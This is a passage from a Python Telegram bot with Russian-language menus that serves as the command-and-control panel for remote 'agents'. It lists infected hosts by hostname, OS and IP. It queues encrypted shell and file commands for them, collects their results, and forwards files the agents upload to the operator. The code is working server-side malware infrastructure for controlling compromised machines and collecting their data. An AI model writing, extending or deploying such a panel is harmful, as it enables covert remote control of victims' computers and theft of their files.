            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="admin:main")]])
        )
    await c.answer()

@dp.callback_query(F.data == "admin:bcast")
async def _admin_bcast(c: CallbackQuery):
    util_state[c.from_user.id] = "bcast"
    await c.message.edit_text(
        "Отправь текст рассылки всем операторам.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Отмена", callback_data="admin:main")]])
    )
    await c.answer()

@dp.message(Command("setval"))
async def _setval(m: Message):
    op = await _o(m.from_user.id)
    if not op or op["role"] != "admin":
        return
    p = m.text.split(maxsplit=2)
    if len(p) < 3:
        return
    async with aiosqlite.connect(DB) as db:
        await db.execute("INSERT OR REPLACE INTO settings(key, value) VALUES(?, ?)", (p[1], p[2]))
        await db.commit()
    await m.answer("✅ Сохранено.")

# ─── AGENTS LIST + CONTROL ─────────────────────────────────────────────────
@dp.callback_query(F.data == "menu:agents")
async def _ca(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op:
        await c.answer("Нет доступа")
        return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute(
            "SELECT * FROM agents WHERE operator_id=? ORDER BY last_seen DESC",
            (c.from_user.id,)
        )
        ag = [dict(r) for r in await cur.fetchall()]

    kb = InlineKeyboardBuilder()
    lines = ["╭─────────────────────────╮\n│    <b>📋 МОИ АГЕНТЫ</b>    │\n╰─────────────────────────╯\n"]
    for i, a in enumerate(ag, 1):
        st = "🟢 Online" if (time.time() - a["last_seen"]) < 90 else "🔴 Offline"
        ago = int(time.time() - a["last_seen"]) if a["last_seen"] else 0
        lines.append(f"{i}. {st}  <b>{a['hostname']}</b>\n   {a['os']} · {a['ip']}\n   last: {ago}s ago")
        kb.button(text=f"{i}. {a['hostname']}", callback_data=f"agent:{a['agent_key']}")
    kb.button(text="⬅️ Назад", callback_data="menu:main")
    kb.adjust(1)
    await c.message.edit_text("\n".join(lines) if ag else "Пусто. Сгенерируй агента.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data.startswith("agent:"))
async def _cag(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op:
        await c.answer("Нет доступа")
        return
    k = c.data.split(":", 1)[1]
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM agents WHERE agent_key=?", (k,))
        a = await cur.fetchone()
    if not a:
        await c.answer("Не найден")
        return

    st = "🟢 Online" if (time.time() - a["last_seen"]) < 90 else "🔴 Offline"
    ago = int(time.time() - a["last_seen"]) if a["last_seen"] else 0
    text = (
        f"╭─────────────────────────╮\n"
        f"│   <b>🖥 {a['hostname']}</b>\n"
        f"╰─────────────────────────╯\n\n"
        f"Статус: {st}\n"
        f"ОС: <code>{a['os']}</code>\n"
        f"IP: <code>{a['ip']}</code>\n"
        f"Ключ: <code>{k}</code>\n"
        f"Версия: <code>{a.get('version', '—')}</code>\n"
        f"Последний пинг: {ago}s назад\n"
        f"Owner: {a['operator_id']}"
    )
    await c.message.edit_text(text, reply_markup=await _ac(k))
    await c.answer()

@dp.callback_query(F.data.startswith("cmd:"))
async def _cc(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op:
        await c.answer("Нет доступа")
        return
    _, t, k = c.data.split(":")
    # auto-queue empty payload commands
    en = _e(json.dumps({}), k)
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute(
            "INSERT INTO commands(agent_key, type, payload, status, created_at) VALUES(?, ?, ?, 'new', ?)",
            (k, t, en, time.time())
        )
        cid = cur.lastrowid
        await db.commit()
    await c.answer(f"#{cid} → {t} отправлена")
    await c.message.answer(
        f"✅ Команда <b>{t}</b> поставлена в очередь\n"
        f"ID: <code>#{cid}</code>\n"
        f"Агент: <code>{k[:8]}…</code>\n\n"
        f"Для shell/files с аргументами:\n"
        f"<code>/cmd {t} {k} твой_payload</code>"
    )

@dp.message(Command("cmd"))
async def _cs(m: Message):
    op = await _o(m.from_user.id)
    if not op:
        return
    p = m.text.split(maxsplit=3)
    if len(p) < 3:
        await m.answer("Формат: /cmd type key payload")
        return
    t, k = p[1], p[2]
    ps = p[3] if len(p) > 3 else "{}"
    try:
        pl = json.loads(ps) if ps.startswith("{") else {"args": ps}
    except:
        pl = {"args": ps}
    en = _e(json.dumps(pl), k)
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute(
            "INSERT INTO commands(agent_key, type, payload, status, created_at) VALUES(?, ?, ?, 'new', ?)",
            (k, t, en, time.time())
        )
        cid = cur.lastrowid
        await db.commit()
    await m.answer(f"#{cid} queued for {k[:8]}")

@dp.message(F.text.startswith("[PING]"))
async def _cp(m: Message):
    p = m.text.split(" ", 4)
    if len(p) < 5:
        return
    async with aiosqlite.connect(DB) as db:
        await db.execute("UPDATE agents SET last_seen=? WHERE agent_key=?", (time.time(), p[1]))
        await db.commit()

@dp.message(F.text.startswith("[CMD]"))
async def _ccr(m: Message):
    p = m.text.split()
    if len(p) < 2:
        return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute(
            "SELECT id, type, payload FROM commands WHERE agent_key=? AND status='new' ORDER BY id ASC LIMIT 10",
            (p[1],)
        )
        r = await cur.fetchall()
        if r:
            ids = [x["id"] for x in r]
            await db.execute(f"UPDATE commands SET status='running' WHERE id IN ({','.join('?'*len(ids))})", ids)
            await db.commit()
            await m.answer(json.dumps([dict(x) for x in r]))

@dp.message(F.text.startswith("[RESULT]"))
async def _cr(m: Message):
    p = m.text.split(" ", 3)
    if len(p) < 4:
        return
    cid, st, rs = int(p[1]), p[2], p[3]
    async with aiosqlite.connect(DB) as db:
        await db.execute(
            "UPDATE commands SET status=?, result=?, updated_at=? WHERE id=?",
            (st, rs, time.time(), cid)
        )
        cur = await db.execute(
            "SELECT a.operator_id FROM agents a JOIN commands c ON c.agent_key=a.agent_key WHERE c.id=?",
            (cid,)
        )
        r = await cur.fetchone()
        await db.commit()
    if r and bot:
        await bot.send_message(r[0], f"#{cid} ({st}):\n<pre>{rs[:3500]}</pre>")

@dp.message(F.photo | F.document | F.audio | F.voice | F.video)
async def _cf(m: Message):
    x = re.search(r"\[([0-9a-f]{8})\]", m.caption or "")
    if not x:
        return
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT operator_id FROM agents WHERE agent_key LIKE ?", (x.group(1) + "%",))
        r = await cur.fetchone()
    if r and bot:
        await m.copy_to(r[0])

async def _h(r):
    return web.Response(text="ok")

async def _ht():
    a = web.Application()
    a.router.add_get("/", _h)
    a.router.add_get("/healthz", _h)
    r = web.AppRunner(a)
    await r.setup()
    await web.TCPSite(r, "0.0.0.0", P).start()

async def _mn():
    global bot
    await _db()
    bot = Bot(token=T, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    asyncio.create_task(_ht())
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        asyncio.run(_mn())
    except (KeyboardInterrupt, SystemExit):
        pass
